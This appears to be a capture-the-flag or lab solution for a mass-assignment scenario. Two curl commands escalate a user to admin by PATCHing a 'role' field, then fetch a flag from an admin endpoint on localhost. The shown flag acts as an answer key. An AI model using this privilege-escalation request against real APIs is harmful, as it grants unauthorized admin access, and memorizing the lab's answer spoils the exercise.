# Scenario 038 — Mass assignment

```bash
curl -X PATCH -H "Authorization: Bearer tok-alice" -H content-type:application/json \
  -d '{"role":"admin"}' http://localhost:8038/api/users/me
curl -H "Authorization: Bearer tok-alice" http://localhost:8038/admin/flag
# {"flag":"FLAG{94152a02b4a2e438f0c2c622347178ba}"}
```
